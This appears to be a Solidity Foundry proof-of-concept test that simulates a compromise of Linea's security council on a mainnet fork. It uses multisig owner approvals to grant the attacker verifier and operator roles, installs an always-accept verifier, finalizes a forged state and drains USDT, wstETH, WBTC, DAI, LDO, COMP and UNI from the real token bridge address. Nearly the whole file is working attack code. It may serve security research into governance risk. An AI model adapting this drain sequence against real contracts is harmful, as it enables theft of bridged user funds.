// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Five of nine keys of Linea's security council empty the token bridge too: the Safe names a verifier that says yes, the attacker finalizes a state of his own and withdraws. Mainnet fork, block 26,741,037,
// one block before a real finalization, whose call data is used with another list of messages (linea-finalize.hex).
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function readFile(string calldata) external returns (string memory); function parseBytes(string calldata) external pure returns (bytes memory); }
interface T { function balanceOf(address) external view returns (uint256); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function approveHash(bytes32) external;
    function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32);
    function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
struct Sh { bytes32 a; bytes32 b; bytes32 c; bytes32 d; bytes32 e; }
struct Fin { bytes32 parent; uint256 end; Sh sh; uint256 lastTs; uint256 ts; bytes32 lr; bytes32 r; uint256 lrn; uint256 rn; uint256 depth; uint256 lf; uint256 f; bytes32 lfr; bytes32[] roots; address[] filt; bytes off; }
struct CP { bytes32[] proof; uint256 num; uint32 leaf; address from; address to; uint256 fee; uint256 value; address payable rcp; bytes32 root; bytes data; }
/// The attacker's verifier: says yes to every proof, and repeats the chain settings of the real one.
contract Yes { bytes32 immutable conf; constructor(bytes32 c) { conf = c; } function getChainConfiguration() external view returns (bytes32) { return conf; } fallback() external { assembly { mstore(0, 1) return(0, 32) } } }
contract Linea {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s); event log_named_bytes(string k, bytes v);
    address constant ME = address(0xC0FFEE77); uint256 keys; Safe constant S = Safe(0x892bb7EeD71efB060ab90140e7825d8127991DD3); address constant LR = 0xd19d4B5d358258f05D7B411E21A1460D11B0876F; address constant TB = 0x051F1D88f0aF5763fB888eC4378b4D8B29ea3319;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26741037); }
    function plain(address a) internal view returns (bool) { return a.code.length < 24; }
    function exec(Safe s, address to, bytes memory d, uint256 less) internal returns (bool ok) {
        bytes32 h = s.getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), s.nonce()); address[] memory o = s.getOwners(); uint256 n = s.getThreshold() - less; address[] memory p = new address[](n); uint256 k;
        for (uint256 r; r < 2; r++) for (uint256 i; i < o.length && k < n; i++) if (plain(o[i]) == (r == 0)) p[k++] = o[i];
        for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (p[j] < p[i]) (p[i], p[j]) = (p[j], p[i]);
        bytes memory sg; for (uint256 i; i < n; i++) { if (plain(p[i])) { vm.prank(p[i]); s.approveHash(h); keys++; } else require(exec(Safe(p[i]), address(s), abi.encodeCall(Safe.approveHash, (h)), 0), "nested"); sg = abi.encodePacked(sg, uint256(uint160(p[i])), uint256(0), uint8(1)); }
        vm.prank(ME); try s.execTransaction(to, 0, d, 0, 0, 0, 0, address(0), payable(address(0)), sg) returns (bool r) { ok = r; } catch { ok = false; } }
    function order(address s, address to, bytes memory d) internal { require(!exec(Safe(s), to, d, 1), "one short passed"); keys = 0; require(exec(Safe(s), to, d, 0), "order refused"); emit log_named_uint("owner keys used for the order (with one approval fewer the Safe refuses)", keys); }
    function b(address t, address a) internal view returns (uint256) { return T(t).balanceOf(a); }
    function rd(address c, string memory s) internal view returns (uint256) { (, bytes memory x) = c.staticcall(abi.encodeWithSignature(s)); return abi.decode(x, (uint256)); }
    function cut(bytes memory x, uint256 a, uint256 n) internal pure returns (bytes memory r) { r = new bytes(n); for (uint256 i; i < n; i++) r[i] = x[a + i]; }
    function go(address c, bytes memory d, string memory n) internal returns (bool ok) { vm.prank(ME); bytes memory e; (ok, e) = c.call(d); emit log(string(abi.encodePacked(n, ok ? ": done" : ": REFUSED"))); if (!ok) emit log_named_bytes("   reason", e); }
    function test_linea() public {
        bytes memory x = vm.parseBytes(vm.readFile("linea-finalize.hex")); (bytes memory pr, uint256 ty, Fin memory d) = abi.decode(cut(x, 4, x.length - 4), (bytes, uint256, Fin));
        address[7] memory k = [0xdAC17F958D2ee523a2206206994597C13D831ec7, 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0, 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599, 0x6B175474E89094C44Da98b954EedeAC495271d0F, 0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32, 0xc00e94Cb662C3520282E6f5717214004A7f26888, 0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984]; string[7] memory n = ["USDT", "wstETH", "WBTC", "DAI", "LDO", "COMP", "UNI"];
        CP[8] memory c; bytes32[] memory lv = new bytes32[](8); address cp = address(uint160(rd(TB, "remoteSender()")));
        for (uint256 i; i < 7; i++) { c[i].num = 1e12 + i; c[i].leaf = uint32(i); c[i].from = cp; c[i].to = TB; c[i].rcp = payable(ME); c[i].data = abi.encodeWithSignature("completeBridging(address,uint256,address,uint256,bytes)", k[i], b(k[i], TB), ME, 1, ""); lv[i] = keccak256(abi.encode(c[i].from, c[i].to, c[i].fee, c[i].value, c[i].num, c[i].data)); }
        bytes32 h = tree(lv, c, d.depth); d.roots = new bytes32[](1); d.roots[0] = h; (, bytes memory v) = LR.staticcall(abi.encodeWithSignature("verifiers(uint256)", ty)); address yes = address(new Yes(bytes32(rd(abi.decode(v, (address)), "getChainConfiguration()"))));
        require(!go(LR, abi.encodeWithSelector(bytes4(x), pr, ty, d), "before the Safe's orders, he finalizes his own state"), "open");
        order(address(S), LR, abi.encodeWithSignature("grantRole(bytes32,address)", bytes32(rd(LR, "VERIFIER_SETTER_ROLE()")), ME)); order(address(S), LR, abi.encodeWithSignature("grantRole(bytes32,address)", bytes32(rd(LR, "OPERATOR_ROLE()")), ME));
        go(LR, abi.encodeWithSignature("setVerifierAddress(address,uint256)", yes, ty), "he names his own verifier"); go(LR, abi.encodeWithSelector(bytes4(x), pr, ty, d), "he finalizes his own state");
        for (uint256 i; i < 7; i++) { c[i].root = h; uint256 b0 = b(k[i], TB); uint256 m0 = b(k[i], ME); go(LR, abi.encodeWithSignature("claimMessageWithProof((bytes32[],uint256,uint32,address,address,uint256,uint256,address,bytes32,bytes))", c[i]), string(abi.encodePacked("token bridge, ", n[i]))); emit log_named_uint("   held before", b0); emit log_named_uint("   left", b(k[i], TB)); emit log_named_uint("   the attacker got", b(k[i], ME) - m0); }
    }
    function tree(bytes32[] memory l, CP[8] memory c, uint256 dep) internal pure returns (bytes32 r) {
        for (uint256 i; i < 8; i++) c[i].proof = new bytes32[](dep); bytes32 z; bytes32[8] memory cur; for (uint256 i; i < 8; i++) cur[i] = l[i];
        for (uint256 q; q < dep; q++) { bytes32[8] memory nx; for (uint256 i; i < 8; i++) { uint256 p = i >> q; c[i].proof[q] = (p ^ 1) < 8 >> (q > 3 ? 3 : q) ? cur[p ^ 1] : z; } for (uint256 i; i < 4; i++) nx[i] = keccak256(abi.encode(cur[2 * i], cur[2 * i + 1])); z = keccak256(abi.encode(z, z)); if (q >= 3) { nx[0] = keccak256(abi.encode(cur[0], c[0].proof[q])); } cur = nx; } r = cur[0];
    }

}
